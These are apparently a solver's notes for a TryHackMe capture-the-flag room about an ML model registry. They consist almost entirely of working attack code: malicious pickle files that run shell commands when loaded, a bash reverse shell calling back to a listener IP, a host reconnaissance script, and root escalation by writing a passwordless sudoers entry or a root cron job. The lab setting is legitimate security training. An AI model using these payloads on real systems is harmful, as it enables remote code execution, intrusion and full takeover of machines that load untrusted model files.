## TryHackMe room Dotwut's ModelForge https://tryhackme.com/room/dotwutsmodelforge
## YouTube walk through: https://youtu.be/_Vm1xefhDHs


```
import pickle, os
class P:
    def __reduce__(self):
        return (os.system, ("id",))
open("x.bin","wb").write(pickle.dumps(P()))
```

```
import pickle

CMD = "id;ls -la;ls /home"

expr = ("type(__import__('subprocess').run(%r, shell=True, capture_output=True)"
        ".stdout.decode(errors='replace'), (), {})()" % CMD)

class P:
    def __reduce__(self):
        return (eval, (expr,))

with open("model1.bin", "wb") as f:
    f.write(pickle.dumps(P()))
```

#### shell

```
import pickle

# Your listening IP and port
LHOST = "10.112.83.29"
LPORT = 4444

# Reverse shell command
CMD = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"

expr = ("type(__import__('subprocess').run(%r, shell=True, capture_output=True)"
        ".stdout.decode(errors='replace'), (), {})()" % CMD)

class P:
    def __reduce__(self):
        return (eval, (expr,))

with open("shell.bin", "wb") as f:
    f.write(pickle.dumps(P()))
```

### recon

```
#!/bin/bash
# recon.sh
# chmod +x recon.sh

OUT="$(dirname "$0")/recon_result.txt"

{
  echo "=== date ==="; date
  echo "=== id ==="; id
  echo "=== whoami ==="; whoami
  echo "=== hostname ==="; hostname
  echo "=== groups"; groups
  echo "=== pwd ==="; pwd
  echo "=== uname -a ==="; uname -a
  echo "=== ls -la (cwd) ==="; ls -la
  echo "=== ls -la / ==="; ls -la /
  echo "=== env ==="; env
  echo "=== sudo version"; sudo -V 2>&1 | head -20
  echo "=== sudoers"; ls -la /etc/sudoers /etc/sudoers.d 2>&1
  echo "=== sudo -n -l ==="; sudo -n -l 2>&1
  echo "=== ps aux ==="; ps aux 2>/dev/null || ps -ef
  echo "=== netstat/ss ==="; (ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null)
  echo "=== /etc/passwd (tail) ==="; tail -n 20 /etc/passwd
  echo "=== find SUID ==="; find / -perm -4000 -type f 2>/dev/null | head -n 50
} > "$OUT" 2>&1

chmod 666 "$OUT" 2>/dev/null
```

### shell as modelsvc

```
#!/bin/bash

bash -c 'bash -i >& /dev/tcp/10.112.83.29/1234 0>&1'
    
### rsync sudo privesc
```

#### root

#### Option 1
```
mkdir -p /opt/modelforge/shared-registry/etc
```
```
mkdir -p "/opt/modelforge/shared-registry/etc/sudoers.d"
printf 'modelsvc ALL=(ALL:ALL) NOPASSWD: ALL\n' > "/opt/modelforge/shared-registry/etc/sudoers.d/modelsvc"
chmod 0440 "/opt/modelforge/shared-registry/etc/sudoers.d/modelsvc"
```

#### Option 2

```
mkdir -p /opt/modelforge/shared-registry/etc/cron.d
```

```
cat > /opt/modelforge/shared-registry/etc/cron.d/mf-test <<'EOF'
* * * * * root /bin/bash -c 'head -c7 /root/flag3.txt > /tmp/cron_proof.txt; whoami >> /tmp/cron_proof.txt'
EOF
```
